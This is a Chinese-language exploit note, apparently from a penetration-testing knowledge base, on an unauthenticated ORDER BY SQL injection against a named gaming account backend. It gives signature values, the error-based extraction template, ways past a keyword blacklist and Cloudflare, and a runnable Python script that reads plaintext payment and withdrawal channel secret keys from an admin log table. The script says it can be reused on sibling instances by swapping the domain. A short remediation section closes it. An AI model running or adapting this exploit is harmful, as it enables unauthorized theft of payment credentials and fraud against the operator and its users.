# 账号后端 acc-q48g4xlr41.mplgames.org：system_oper_log 明文记录提现/支付渠道 secret_key

> 注入底座（签名口径、最小复现、extractvalue 模板、黑名单边界、Python 骨架）见 **kb643** `mplgames-acc-teamdetailday-sort-sqli` 与 **kb590** `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`。
> 本条只记**数据面结论与读数配方**，不重复讲注入原理。

## 0. 一句话

同一族 cc-account-api 的 `POST /api/agent/teamDetailDay` 存在未授权 `sort` ORDER BY 注入。生产管理库 `` `p12_cc-admin-api`.system_oper_log `` 的 `request_data` **长期明文保存提现/支付渠道配置的提交体**：8.57 万行中 **1,298 行含 `secret_key`**（1,294 行 `router=/store/withdrawChannelConfig/update/*`，4 行 `/store/paymentPlatformConfig/*`）。无需任何凭据即可批量读出这套生产环境的支付/提现渠道密钥，属于**支付渠道密钥泄露**而不仅是"日志泄露"。

## 1. 前置条件

- 目标：`https://acc-q48g4xlr41.mplgames.org`（cc-account-api，PHP webman + illuminate/database + PDO）。
- 后端 MySQL **8.0.43**，`@@hostname = ip-172-30-0-160`，`database() = p12_cc-pay-center`。
- **无需**账号 / 会话 / Cookie / Token，全程只读 SELECT，无写操作。
- URL 侧签名：固定 `?sign=md5("") = d41d8cd98f00b204e9800998ecf8427e`（中间件不校验）。
- body 侧签名：`sign = md5(f"{ms},{uid},{search}")`，例 `md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc`。
- **`sort` 不在签名覆盖范围**，改 sort 无需重签；`uid` 不必真实存在。
- 出口：该 zone 前置 Cloudflare，需选不被 1006/1020 拦的出口（本次 `socks5h://127.0.0.1:10808`）。
- schema 名带 `p12_` 前缀且含连字符，引用**必须加反引号**：`` `p12_cc-admin-api` ``。

## 2. 基线与注入判定（必做，30 秒）

基线：

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-q48g4xlr41.mplgames.org
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-05&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

判定注入——只把 `sort` 改成 `desc'`，**sign 不重算**：

```
HTTP 500 / 约 7651B
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

判据：**500 + MySQL 1064 + 回显里能看到拼进去的 `desc'`**，三者同时成立。

## 3. 读数模板

```
sort=desc,extractvalue(1,concat(0x7e,substr((<任意标量子查询>),<offset>,31)))
```

- `0x7e`=`~` 为分隔符，结果出现在 `XPATH syntax error: '~...'` 中。
- 单发约 **31 字符**，长内容按 `offset = 1, 32, 63, …` 分段。
- 多值用 `concat_ws(0x7c, ...)`（`0x7c`=`|`）合并，省请求数。
- 子查询必须是标量（单行单列），多行场景加 `limit 1` + `order by id desc` 保证确定性。
- 应用层黑名单会静默吞掉 `@@hostname` / `user()` / `load_file()`（回退成 200 空 list）；需要实例信息时走 `performance_schema.global_variables`，`variable_name` 用十六进制。

## 4. 量化：到底有多少行含明文密钥

```sql
-- 快照：总量 | 含 secret_key 的行数
select concat_ws(0x7c,
  count(*),
  sum(request_data like '%secret_key%'))
from `p12_cc-admin-api`.system_oper_log
```

回显：`'~85721|1298'`

> 行数会随业务增长（同实例前一阶段为 85682 行），**每次都要重读**，不要硬编码。

## 5. 按 router 分流：密钥来自哪些写操作

```sql
select group_concat(concat_ws(0x3a,router,count(*)) separator 0x3b)
from `p12_cc-admin-api`.system_oper_log
where request_data like '%secret_key%'
group by router
```

回显（分片拼接后）：

```
/store/withdrawChannelConfig/update/385:1294;/store/paymentPlatformConfig/...:4
```

结论：**99.7% 来自提现渠道配置的 update 接口**，其余来自支付平台配置。即这两类后台写操作的完整请求体被原样落库。

## 6. 顺带做的字段普查（一次请求多个计数）

```sql
select concat_ws(0x7c,
  sum(request_data like '%cloudflare%'),
  sum(request_data like '%api_token%'),
  sum(request_data like '%access_key%'),
  sum(request_data like '%secret_key%'),
  sum(request_data like '%nameserver%'),
  sum(request_data like '%origin%'),
  sum(request_data like '%admin_url%'),
  sum(request_data like '%server_ip%'))
from `p12_cc-admin-api`.system_oper_log
```

回显：`'~0|0|0|1298|0|0|0|0'`

用途：判断该日志除了支付密钥外还泄露了哪类配置（本实例只有 `secret_key` 命中，其他为 0）。**换实例必须重跑**，不同品牌的后台功能集不同。

## 7. 抽一行样例验证"是真明文"（不是掩码/占位）

```sql
select concat_ws(0x7c,
  id, username, router, length(request_data),
  substr(request_data, locate('secret_key', request_data), 31))
from `p12_cc-admin-api`.system_oper_log
where request_data like '%secret_key%'
order by id desc
limit 1
```

分段回显（offset 1 / 32 / 63）：

```
'~63821|<运维账号>|/store/withdrawChanne'
'~lConfig/update/385|1387|secret_'
'~ey":"<REDACTED:十六进制串，≥18 字符可见>'
```

判据：

- `length(request_data)=1387` 说明是完整提交体而非摘要；
- `locate('secret_key', request_data)` 之后直接跟 `":"` + 十六进制串，**无 `***`、无空值** ⇒ 明文；
- 同一行 `router` 指向渠道配置 update 接口 ⇒ 该串就是渠道密钥本体。

取完整值（同一条子查询多次执行，结果确定）：

```python
# 从 locate 处开始，每 31 字符一取
base = "locate('secret_key',request_data)"
# 第 k 段：substr(request_data, locate(...)+31*k, 31)
```

> 密钥原值不入库。复现者在自己环境读到后立即脱敏记录，只在受控范围内使用。

## 8. 复现脚本（可直接跑）

```python
import hashlib, re, time, requests

HOST = "https://acc-q48g4xlr41.mplgames.org"   # 同族实例换域名即可（签名口径相同）
URL  = HOST + "/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"
PROX = {"http": "socks5h://127.0.0.1:10808", "https": "socks5h://127.0.0.1:10808"}
TBL  = "`p12_cc-admin-api`.system_oper_log"

def probe(sort, uid="64099670", date="2026-11-05", search=0, ms="AUTO", proxies=PROX):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session(); s.trust_env = False          # 绕本机 fake-IP / 系统代理
    r = s.post(URL, data=body, timeout=25, proxies=proxies)
    time.sleep(3.2)                                      # 串行 ≥3s，别并发
    return r

def xpath(expr, off=1, ln=31, proxies=PROX):
    r = probe(f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{off},{ln})))", proxies=proxies)
    m = re.search(r"XPATH syntax error: '(.*?)'", r.text, re.S)
    return m.group(1) if m else f"[{r.status_code}] {r.text[:160]}"

def read_long(expr, maxlen=400):
    out = ""
    for off in range(1, maxlen, 31):
        c = xpath(expr, off)
        if c.startswith("["): break
        out += c
        if len(c) < 31: break
    return out

print(probe("desc").status_code)                              # 200 基线
print(probe("desc'").status_code, probe("desc'").text[:120])   # 500 + 1064
print(xpath(f"select concat_ws(0x7c,count(*),sum(request_data like '%secret_key%')) from {TBL}"))
print(xpath(f"select concat_ws(0x7c,id,router,length(request_data),"
            f"substr(request_data,locate('secret_key',request_data),31)) "
            f"from {TBL} where request_data like '%secret_key%' order by id desc limit 1"))
```

## 9. 判据 / 证伪

- 成立：基线 200/53B；`sort=desc'` → 500 + 1064；`version()` → `~8.0.43`。
- 本结论成立需要同时满足：
  1. `count(*)|sum(request_data like '%secret_key%')` 回显 `85721|1298`（同数量级即可，随日志增长）；
  2. 按 router 统计以 `withdrawChannelConfig` 为主（~1294）；
  3. 样例行 `request_data` 内 `secret_key":"<十六进制>"` 为明文、非掩码/空值。
- 证伪：`sort=desc'` 仍返回 200 正常 list（sort 未进 SQL）；或 `sum(...)=0`；或样例行里 `secret_key` 是 `***`/空串。
- 误报排除：`sort=NoSuchCol9` 若与基线逐字节同形，说明 sort 根本没拼进 SQL，直接放弃该点。

## 10. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 400 sign err | body sign 缺失或顺序错，必须是 `md5(f"{ms},{uid},{search}")` |
| 200 空 list 以为打不动 | 先看 `desc'` 是否 500；仍 200 说明踩了应用层黑名单（`@@`、`user()` 被静默吞），改走 `performance_schema`/间接子查询 |
| 500 但看不到 SQL | 目标 debug 关闭，只能转布尔/时间盲注；本族多数实例 debug 全开 |
| `Unknown database` / 1064 | schema 名带 `-` 和 `p12_` 前缀，忘加反引号 |
| 回显被截断/以为空 | 单发 31 字符，必须用 `substr` 按 offset 续取；`locate()` 命中位置后要算清偏移 |
| CF 1006 / 403 / 超时 | 换出口；本机 fake-IP 时 Python 用 `trust_env=False`，curl 用 `--noproxy '*'` |
| 行数对不上 | 日志在增长，且同族各实例是独立 RDS；必须在目标实例上重读，不要套用别家的数字 |

## 11. 影响与处置建议

- 影响：`secret_key` 是提现/支付渠道的签名或对接密钥，泄露后可伪造渠道请求、篡改回调、影响资金链路；且与后台管理员凭据泄露（见 kb643）叠加时可形成完整资金面控制。
- 处置：立即轮换所有 `withdrawChannelConfig` / `paymentPlatformConfig` 的 secret_key；对 `system_oper_log.request_data` 做字段级脱敏（白名单化）或加密存储；缩短该类敏感写操作日志的留存期；修复 `sort` 参数化（ORDER BY 白名单）。